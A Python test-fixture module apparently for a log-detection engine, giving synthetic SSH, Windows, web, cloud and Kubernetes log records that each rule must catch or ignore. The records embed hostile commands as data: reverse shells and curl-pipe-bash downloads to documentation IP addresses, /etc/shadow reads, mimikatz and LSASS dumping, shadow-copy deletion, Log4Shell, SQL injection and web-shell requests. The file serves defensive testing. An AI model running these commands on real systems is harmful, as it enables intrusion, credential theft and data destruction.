"""Raw logs for every built-in rule: what it must catch, and what looks like it and is not.

`CASES[rule]` is (catch, ignore), each a list of cases; a case is a list of (seconds, record).
Everything is synthetic: RFC 5737 addresses, RFC 2606 names.
"""
from __future__ import annotations

import json
from datetime import UTC, datetime
from typing import Any

BASE = 1_798_538_400_000            # 2026-12-29T10:00:00Z
BAD, OTHER, HOME = "203.0.113.10", "198.51.100.42", "10.20.4.15"
Record = str | dict[str, Any]
Case = list[tuple[float, Record]]


def stamp(seconds: float) -> str:
    return datetime.fromtimestamp(BASE / 1000 + seconds, UTC).strftime("%Y-%m-%dT%H:%M:%SZ")


def case(*steps: tuple[Any, ...]) -> Case:
    """(record, times=1, every=1): each record, repeated; {i} counts and {ts} is its time."""
    out: Case = []
    at = 0.0
    for step in steps:
        record, times, every = (*step, 1, 1)[:3] if isinstance(step, tuple) else (step, 1, 1)
        text = record if isinstance(record, str) else json.dumps(record)
        for i in range(times):
            out.append((at, text.replace("{i}", str(i)).replace("{ts}", stamp(at))))
            at += every
    return out


def ssh(message: str, host: str = "web-01") -> str:
    return f"{{ts}} {host} sshd[4122]: {message}"


def failed(user: str = "root", ip: str = BAD, host: str = "web-01") -> str:
    return ssh(f"Failed password for {user} from {ip} port 4{{i}} ssh2", host)


def worked(user: str = "deploy", ip: str = BAD, host: str = "web-01") -> str:
    return ssh(f"Accepted password for {user} from {ip} port 50222 ssh2", host)


def sudo(command: str, user: str = "deploy", host: str = "web-01") -> str:
    return f"{{ts}} {host} sudo: {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={command}"


def cron(message: str) -> str:
    return f"{{ts}} web-01 crontab[991]: {message}"


def windows(code: int, channel: str = "Security", host: str = "dc-01.corp.example.com", **data: Any) -> Record:
    return {"@timestamp": "{ts}", "winlog": {"event_id": code, "channel": channel, "computer_name": host, "event_data": data}}


def process(image: str, command: str, parent: str = r"C:\Windows\explorer.exe", host: str = "LON-WS-0442") -> Record:
    return windows(1, "Microsoft-Windows-Sysmon/Operational", host, Image=image, CommandLine=command, ParentImage=parent,
                   User=r"CORP\j.okafor")


def sysmon(code: int, **data: Any) -> Record:
    return windows(code, "Microsoft-Windows-Sysmon/Operational", "LON-WS-0442", **data)


def web(url: str, status: int = 200, ip: str = BAD, agent: str = "Mozilla/5.0", method: str = "GET") -> str:
    return f'{ip} - - [29/Dec/2026:10:00:00 +0000] "{method} {url} HTTP/1.1" {status} 512 "-" "{agent}"'


def aws(name: str, *, error: str = "", user: str = "ci-deploy", identity: dict[str, Any] | None = None, **extra: Any) -> Record:
    record = {"eventTime": "{ts}", "eventSource": "iam.amazonaws.com", "eventName": name, "awsRegion": "eu-west-2",
              "sourceIPAddress": BAD, "recipientAccountId": "111122223333",
              "userIdentity": identity or {"type": "IAMUser", "userName": user}, **extra}
    return {**record, "errorCode": error} if error else record


def okta(kind: str, result: str = "SUCCESS", user: str = "a.kaya@example.com", country: str = "United Kingdom", **extra: Any) -> Record:
    return {"eventType": kind, "published": "{ts}", "actor": {"alternateId": user}, "outcome": {"result": result},
            "client": {"ipAddress": BAD, "geographicalContext": {"country": country, "city": "x"}}, **extra}


def entra(country: str, error: int = 0, **extra: Any) -> Record:
    return {"createdDateTime": "{ts}", "userPrincipalName": "a.kaya@example.com", "ipAddress": BAD,
            "status": {"errorCode": error}, "location": {"countryOrRegion": country}, **extra}


def k8s(verb: str, resource: str, user: str = "dev@example.com", code: int = 200, sub: str = "", namespace: str = "shop",
        **extra: Any) -> Record:
    ref = {"resource": resource, "namespace": namespace, "name": "api-7c9", **({"subresource": sub} if sub else {})}
    return {"auditID": "a-{i}", "stage": "ResponseComplete", "requestReceivedTimestamp": "{ts}", "verb": verb,
            "user": {"username": user}, "sourceIPs": [BAD], "objectRef": ref, "responseStatus": {"code": code},
            "requestURI": "/api/v1/namespaces/shop/pods", **extra}


def connection(source: str, target: str, port: str, sent: int = 100) -> Record:
    return {"ts": "{ts}", "id.orig_h": source, "id.resp_h": target, "id.orig_p": 50000, "id.resp_p": port,
            "proto": "tcp", "orig_bytes": sent, "conn_state": "SF"}


def suricata(severity: int) -> Record:
    return {"timestamp": "{ts}", "event_type": "alert", "src_ip": BAD, "dest_ip": HOME, "dest_port": 443,
            "alert": {"signature": "SAMPLE Possible exploit", "signature_id": 9000001, "severity": severity}}


def lookup(name: str, source: str = HOME) -> Record:
    return {"ts": "{ts}", "id.orig_h": source, "id.resp_h": "10.20.0.2", "query": name}


def intel(outcome: str) -> Record:
    return {"@timestamp": "{ts}", "event.outcome": outcome, "threat.indicator": BAD, "host.name": "web-01"}


PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
WORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
SERVICES = r"C:\Windows\System32\services.exe"
LONG = "a1b2c3d4e5f60718293a4b5c6d7e8f90{i}"

CASES: dict[str, tuple[list[Case], list[Case]]] = {
    # -- identity
    "auth_bruteforce": (
        [case((failed(), 10, 5)), case((windows(4625, TargetUserName="svc", IpAddress=OTHER, LogonType="3"), 12, 2))],
        [case((failed(), 9, 5)), case((failed(), 12, 60)), case((failed(ip="203.0.113.{i}"), 12, 5))]),
    "auth_password_spray": (
        [case((failed("user{i}"), 8, 20)), case((okta("user.session.start", "FAILURE", "user{i}@example.com"), 9, 10))],
        [case((failed("root"), 30, 5)), case((failed("user{i}"), 7, 5))]),
    "auth_bruteforce_success": (
        [case((failed(), 10, 5), worked())],
        [case(worked(), (failed(), 12, 5)), case((failed(), 3, 5), worked()), case((failed(), 12, 5), worked(ip=OTHER))]),
    "auth_two_countries": (
        [case((entra("GB"), 1, 600), entra("BR")), case((okta("user.session.start"), 1, 60), okta("user.session.start", country="Brazil"))],
        [case((entra("GB"), 5, 60)), case((entra("GB"), 1, 4000), entra("BR")), case(entra("GB"), entra("BR", 50126))]),
    "mfa_fatigue": (
        [case((okta("user.mfa.okta_verify.deny_push", "FAILURE"), 5, 30))],
        [case((okta("user.mfa.okta_verify.deny_push", "FAILURE"), 4, 30)),
         case((okta("user.authentication.auth_via_mfa"), 9, 30))]),
    "ssh_root_from_internet": (
        [case(ssh("Accepted publickey for root from 203.0.113.10 port 50022 ssh2"))],
        [case(ssh("Accepted publickey for root from 10.0.0.5 port 50022 ssh2")), case(worked("deploy")), case(failed("root"))]),
    "rdp_from_internet": (
        [case(windows(4624, TargetUserName="j.okafor", IpAddress=BAD, LogonType="10"))],
        [case(windows(4624, TargetUserName="j.okafor", IpAddress="10.1.1.5", LogonType="10")),
         case(windows(4624, TargetUserName="j.okafor", IpAddress=BAD, LogonType="3")),
         case(windows(4624, TargetUserName="j.okafor", IpAddress="-", LogonType="7"))]),
    "kerberoasting": (
        [case((windows(4769, TargetUserName="j.okafor", ServiceName="svc_{i}", TicketEncryptionType="0x17"), 5, 2))],
        [case((windows(4769, TargetUserName="j.okafor", ServiceName="svc_{i}", TicketEncryptionType="0x12"), 9, 2)),
         case((windows(4769, TargetUserName="j.okafor", ServiceName="host{i}$", TicketEncryptionType="0x17"), 9, 2))]),
    "admin_role_granted": (
        [case(okta("user.account.privilege.grant", target=[{"alternateId": "x@example.com"}])),
         case(aws("AttachUserPolicy", requestParameters={"userName": "x", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}))],
        [case(aws("AttachUserPolicy", requestParameters={"userName": "x", "policyArn": "arn:aws:iam::aws:policy/ReadOnlyAccess"}))]),
    "admin_group_member_added": (
        [case(windows(4732, TargetUserName="Administrators", MemberName="CN=x", SubjectUserName="admin")),
         case("{ts} web-01 usermod[88]: add 'mallory' to group 'sudo'")],
        [case(windows(4732, TargetUserName="Print Operators", MemberName="CN=x", SubjectUserName="admin")),
         case("{ts} web-01 usermod[88]: add 'mallory' to group 'games'")]),
    "new_account_made_admin": (
        [case(("{ts} web-01 useradd[80]: new user: name=mallory, UID=1002, GID=1002, home=/home/mallory", 1, 60),
              "{ts} web-01 usermod[88]: add 'mallory' to group 'sudo'")],
        [case("{ts} web-01 useradd[80]: new user: name=mallory, UID=1002, GID=1002, home=/home/mallory",
              "{ts} web-01 usermod[88]: add 'alice' to group 'sudo'")]),
    "mfa_disabled": (
        [case(okta("user.mfa.factor.deactivate")), case(aws("DeactivateMFADevice", requestParameters={"userName": "x"}))],
        [case(okta("user.mfa.factor.deactivate", "FAILURE"))]),
    "entra_risky_signin": (
        [case(entra("GB", riskLevelDuringSignIn="high"))],
        [case(entra("GB", riskLevelDuringSignIn="none")), case(entra("GB", 50126, riskLevelDuringSignIn="high"))]),
    # -- Linux
    "linux_reverse_shell": (
        [case(sudo("/bin/bash -c bash -i >& /dev/tcp/203.0.113.10/4444 0>&1")), case(sudo("/usr/bin/nc 203.0.113.10 4444 -e /bin/sh")),
         case(sudo("/usr/bin/python3 -c import socket,subprocess,os;s=socket.socket()"))],
        [case(sudo("/usr/bin/nc -zv db-01 5432")), case(sudo("/usr/bin/python3 manage.py migrate"))]),
    "linux_download_and_run": (
        [case(sudo("/bin/sh -c curl -s http://198.51.100.7/x.sh | bash")),
         case(sudo("/bin/sh -c wget http://198.51.100.7/a -O /tmp/a && chmod +x /tmp/a"))],
        [case(sudo("/bin/sh -c curl -fsSL https://get.docker.com | sh")), case(sudo("/usr/bin/curl -s https://example.com/health"))]),
    "linux_shadow_read": (
        [case(sudo("/usr/bin/cat /etc/shadow")), case(sudo("/usr/bin/cp /etc/shadow /tmp/s"))],
        [case(sudo("/usr/bin/cat /etc/hosts")), case(sudo("/usr/bin/ls -l /etc/shadow"))]),
    "linux_ssh_key_added": (
        [case(sudo("/bin/sh -c echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys"))],
        [case(sudo("/usr/bin/cat /root/.ssh/authorized_keys"))]),
    "linux_cron_changed": (
        [case(cron("(root) REPLACE (root)")), case(sudo("/usr/bin/tee /etc/cron.d/update"))],
        [case(cron("(root) LIST (root)")), case("{ts} web-01 CRON[1]: (root) CMD (/usr/lib/sa/sa1 1 1)")]),
    "cryptominer": (
        [case(sudo("/tmp/xmrig -o stratum+tcp://pool.example.net:3333"))], [case(sudo("/usr/bin/top"))]),
    "linux_history_cleared": (
        [case(sudo("/bin/bash -c history -c")), case(sudo("/usr/bin/rm -f /root/.bash_history"))],
        [case(sudo("/usr/bin/tail /root/.bash_history"))]),
    "linux_logs_tampered": (
        [case(sudo("/usr/bin/rm -rf /var/log/auth.log")), case(sudo("/usr/bin/systemctl stop auditd"))],
        [case(sudo("/usr/bin/tail -f /var/log/auth.log")), case(sudo("/usr/bin/systemctl restart nginx"))]),
    "linux_sudo_denied": (
        [case("{ts} web-01 sudo: bob : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/su")],
        [case(sudo("/usr/bin/apt update"))]),
    "linux_account_created": (
        [case("{ts} web-01 useradd[80]: new user: name=mallory, UID=1002, GID=1002, home=/home/mallory")],
        [case("{ts} web-01 userdel[80]: delete user 'mallory'")]),
    "linux_setuid_added": (
        [case(sudo("/usr/bin/chmod u+s /usr/bin/find")), case(sudo("/usr/bin/chmod 4755 /tmp/sh"))],
        [case(sudo("/usr/bin/chmod 0755 /srv/app")), case(sudo("/usr/bin/chmod +x /srv/run.sh"))]),
    # -- Windows
    "win_encoded_powershell": (
        [case(process(PS, "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"))],
        [case(process(PS, "powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\backup.ps1")),
         case(process(CMD, "cmd /c echo -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"))]),
    "win_office_spawned_shell": (
        [case(process(CMD, "cmd.exe /c whoami", WORD))],
        [case(process(r"C:\Windows\splwow64.exe", "splwow64.exe", WORD)), case(process(CMD, "cmd.exe"))]),
    "win_clickfix": (
        [case(process(PS, "powershell -w h iwr https://verify.example.net/c.txt | iex"))],
        [case(process(PS, "powershell")), case(process(PS, "powershell iwr https://x.example", r"C:\Program Files\agent.exe"))]),
    "win_lolbin_download": (
        [case(process(r"C:\Windows\System32\certutil.exe", "certutil -urlcache -split -f http://198.51.100.7/a.exe a.exe", CMD)),
         case(process(r"C:\Windows\System32\mshta.exe", "mshta https://cdn.example.org/a.hta", CMD))],
        [case(process(r"C:\Windows\System32\certutil.exe", "certutil -hashfile a.exe SHA256", CMD))]),
    "win_lsass_access": (
        [case(sysmon(10, SourceImage=r"C:\Temp\x.exe", TargetImage=r"C:\Windows\System32\lsass.exe", GrantedAccess="0x1010"))],
        [case(sysmon(10, SourceImage=r"C:\ProgramData\Microsoft\Windows Defender\MsMpEng.exe",
                     TargetImage=r"C:\Windows\System32\lsass.exe", GrantedAccess="0x1010")),
         case(sysmon(10, SourceImage=r"C:\Temp\x.exe", TargetImage=r"C:\Windows\notepad.exe", GrantedAccess="0x1010"))]),
    "win_credential_dump": (
        [case(process(CMD, r"reg save HKLM\SAM C:\temp\sam.save")),
         case(process(CMD, r"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\temp\l.dmp full")),
         case(process(CMD, "mimikatz.exe sekurlsa::logonpasswords exit"))],
        [case(process(CMD, r"reg query HKLM\Software\Microsoft"))]),
    "win_shadow_copies_deleted": (
        [case(process(CMD, "vssadmin.exe delete shadows /all /quiet")), case(process(CMD, "wmic shadowcopy delete")),
         case(process(CMD, "bcdedit /set {default} recoveryenabled No"))],
        [case(process(CMD, "vssadmin list shadows")), case(process(CMD, "wbadmin start backup"))]),
    "ransomware_mass_encryption": (
        [case((sysmon(11, TargetFilename=r"C:\Users\j\Documents\report{i}.docx.locked"), 30, 1))],
        [case((sysmon(11, TargetFilename=r"C:\Users\j\Documents\report{i}.docx"), 60, 1)),
         case((sysmon(11, TargetFilename=r"C:\Users\j\Documents\report{i}.docx.locked"), 20, 1))]),
    "win_log_cleared": ([case(windows(1102, SubjectUserName="admin"))], [case(windows(4634, TargetUserName="admin"))]),
    "security_tool_disabled": (
        [case(windows(5001, "Microsoft-Windows-Windows Defender/Operational")),
         case(process(PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true")), case(aws("DeleteDetector"))],
        [case(process(PS, "powershell Get-MpPreference")), case(process(CMD, "sc query WinDefend"))]),
    "win_psexec_service": (
        [case(windows(7045, "System", ServiceName="PSEXESVC", ImagePath=r"%SystemRoot%\PSEXESVC.exe")),
         case(windows(7045, "System", ServiceName="kXbqTw", ImagePath=r"%COMSPEC% /c powershell -nop"))],
        [case(windows(7045, "System", ServiceName="Dropbox Update", ImagePath=r"C:\Program Files\Dropbox\u.exe"))]),
    "win_service_installed": (
        [case(windows(7045, "System", ServiceName="Agent", ImagePath=r"C:\Program Files\agent.exe"))],
        [case(windows(7036, "System", ServiceName="Agent"))]),
    "win_scheduled_task": (
        [case(windows(4698, TaskName=r"\Updater", SubjectUserName="j")),
         case(process(CMD, r"schtasks /create /tn x /tr C:\Users\Public\a.exe /sc onlogon"))],
        [case(windows(4698, TaskName=r"\Microsoft\Windows\Defrag\ScheduledDefrag", SubjectUserName="SYSTEM")),
         case(process(CMD, "schtasks /query"))]),
    "win_run_key": (
        [case(sysmon(13, TargetObject=r"HKU\S-1\Software\Microsoft\Windows\CurrentVersion\Run\x", Details=r"C:\Users\j\AppData\Roaming\x.exe"))],
        [case(sysmon(13, TargetObject=r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\Agent", Details=r"C:\Program Files\Agent\a.exe")),
         case(sysmon(13, TargetObject=r"HKLM\System\Setup", Details=r"C:\Temp\x"))]),
    "discovery_burst": (
        [case(process(CMD, "whoami /all"), process(CMD, "net user /domain"), process(CMD, "ipconfig /all"), process(CMD, "nltest /dclist:corp"))],
        [case((process(CMD, "whoami"), 9, 5)), case(process(CMD, "ipconfig"), process(CMD, "ping db-01"))]),
    "malware_found": (
        [case(windows(1116, "Microsoft-Windows-Windows Defender/Operational"))],
        [case(windows(1000, "Microsoft-Windows-Windows Defender/Operational"))]),
    # -- web
    "web_sql_injection": (
        [case(web("/item.php?id=1%27%20OR%201=1--")), case(web("/item?id=1+UNION+SELECT+user,pass+FROM+users")),
         case(web("/", agent="sqlmap/1.8#stable"))],
        [case(web("/search?q=select+a+union+rep")), case(web("/item?id=15&sort=asc"))]),
    "web_path_traversal": (
        [case(web("/download?file=../../../../etc/passwd", 200)), case(web("/.env", 404)), case(web("/%2e%2e/%2e%2e/win.ini", 400))],
        [case(web("/docs/a..b/file.html")), case(web("/images/logo.png"))]),
    "web_log4shell": (
        [case(web("/", agent="${jndi:ldap://203.0.113.9/a}")), case(web("/?x=${${lower:j}ndi:rmi://203.0.113.9/a}"))],
        [case(web("/?price=$%7Bamount%7D")), case(web("/", agent="Java/1.8"))]),
    "web_shell": (
        [case(web("/uploads/a.php?cmd=whoami", method="POST")), case(web("/index.php?cmd=cat+/etc/passwd"))],
        [case(web("/uploads/a.php", 404)), case(web("/uploads/photo.jpg")), case(web("/index.php?page=2"))]),
    "web_xss": ([case(web("/?q=<script>alert(1)</script>"))], [case(web("/?q=script+kiddie"))]),
    "web_scanner": (
        [case((web("/admin{i}/", 404), 25, 2))],
        [case((web("/favicon.ico", 404), 60, 2)), case((web("/p{i}", 200), 60, 2))]),
    # -- network
    "net_port_scan": (
        [case((connection(BAD, HOME, "1{i}"), 20, 1))],
        [case((connection(BAD, HOME, "443"), 60, 1)), case((connection(BAD, HOME, "1{i}"), 15, 1))]),
    "net_host_sweep": (
        [case((connection(HOME, "10.20.4.1{i}", "445"), 20, 1))],
        [case((connection(HOME, "10.20.4.1{i}", "443"), 30, 1)), case((connection(HOME, "10.20.4.9", "445"), 30, 1))]),
    "net_large_upload": (
        [case((connection(HOME, BAD, "443", 120_000_000), 5, 60))],
        [case((connection(HOME, BAD, "443", 1_000_000), 50, 10)), case((connection(HOME, "10.9.9.9", "443", 900_000_000), 2, 10))]),
    "dns_tunnel": (
        [case((lookup(LONG + ".t.example.net"), 40, 2))],
        [case((lookup("www{i}.example.net"), 60, 2)), case((lookup(LONG + ".amazonaws.com"), 60, 2))]),
    "ids_alert_high": ([case(suricata(1))], [case(suricata(3))]),
    "ids_alert": ([case(suricata(3))], [case(suricata(1))]),
    "threat_intel_match": ([case(intel("success"))], [case(intel("failure")), case(web("/"))]),
    "threat_intel_blocked": ([case(intel("failure"))], [case(intel("success"))]),
    # -- cloud
    "aws_root_used": (
        [case(aws("ConsoleLogin", identity={"type": "Root"}, responseElements={"ConsoleLogin": "Success"}))],
        [case(aws("ListBuckets")), case(aws("CreateBucket", identity={"type": "Root", "invokedBy": "x.amazonaws.com"}))]),
    "aws_console_no_mfa": (
        [case(aws("ConsoleLogin", responseElements={"ConsoleLogin": "Success"}, additionalEventData={"MFAUsed": "No"}))],
        [case(aws("ConsoleLogin", responseElements={"ConsoleLogin": "Success"}, additionalEventData={"MFAUsed": "Yes"})),
         case(aws("ConsoleLogin", responseElements={"ConsoleLogin": "Failure"}, additionalEventData={"MFAUsed": "No"}))]),
    "aws_logging_stopped": ([case(aws("StopLogging"))], [case(aws("StopLogging", error="AccessDenied")), case(aws("DescribeTrails"))]),
    "aws_access_key_created": (
        [case(aws("CreateAccessKey", requestParameters={"userName": "backup"}))], [case(aws("CreateAccessKey"))]),
    "aws_security_group_open": (
        [case(aws("AuthorizeSecurityGroupIngress", requestParameters={"ipPermissions": {"items": [
            {"toPort": 22, "ipRanges": {"items": [{"cidrIp": "0.0.0.0/0"}]}}]}}))],
        [case(aws("AuthorizeSecurityGroupIngress", requestParameters={"ipPermissions": {"items": [
            {"toPort": 443, "ipRanges": {"items": [{"cidrIp": "0.0.0.0/0"}]}}]}})),
         case(aws("AuthorizeSecurityGroupIngress", requestParameters={"ipPermissions": {"items": [
             {"toPort": 22, "ipRanges": {"items": [{"cidrIp": "10.0.0.0/8"}]}}]}}))]),
    "aws_bucket_public": (
        [case(aws("PutBucketPolicy", requestParameters={"bucketPolicy": {"Statement": [{"Effect": "Allow", "Principal": "*"}]}})),
         case(aws("DeletePublicAccessBlock"))],
        [case(aws("PutBucketPolicy", requestParameters={"bucketPolicy": {"Statement": [{"Principal": {"AWS": "arn:aws:iam::1:root"}}]}}))]),
    "aws_permission_probing": (
        [case((aws("ListUsers", error="AccessDenied"), 10, 5))],
        [case((aws("ListUsers"), 30, 5)), case((aws("ListUsers", error="AccessDenied"), 9, 5))]),
    "aws_secrets_harvest": (
        [case((aws("GetSecretValue", requestParameters={"secretId": "prod/db{i}"}), 10, 5))],
        [case((aws("GetSecretValue", requestParameters={"secretId": "prod/db"}), 40, 5))]),
    "k8s_exec": (
        [case(k8s("create", "pods", sub="exec"))],
        [case(k8s("create", "pods", "system:serviceaccount:kube-system:x", sub="exec")), case(k8s("list", "pods"))]),
    "k8s_privileged_pod": (
        [case(k8s("create", "pods", requestObject={"spec": {"containers": [{"securityContext": {"privileged": True}}]}}))],
        [case(k8s("create", "pods", requestObject={"spec": {"containers": [{"securityContext": {"privileged": False}}]}})),
         case(k8s("create", "pods", namespace="kube-system", requestObject={"spec": {"hostPID": True}}))]),
    "k8s_anonymous": (
        [case(k8s("list", "secrets", "system:anonymous"))],
        [case(k8s("list", "secrets", "system:anonymous", 403)), case(k8s("get", "x", "system:anonymous", requestURI="/healthz"))]),
    "entra_app_consent": (
        [case({"activityDisplayName": "Consent to application", "activityDateTime": "{ts}", "result": "success",
               "initiatedBy": {"user": {"userPrincipalName": "a.kaya@example.com"}}, "targetResources": [{"displayName": "MailSync"}]})],
        [case({"activityDisplayName": "Update user", "activityDateTime": "{ts}", "result": "success"})]),
}
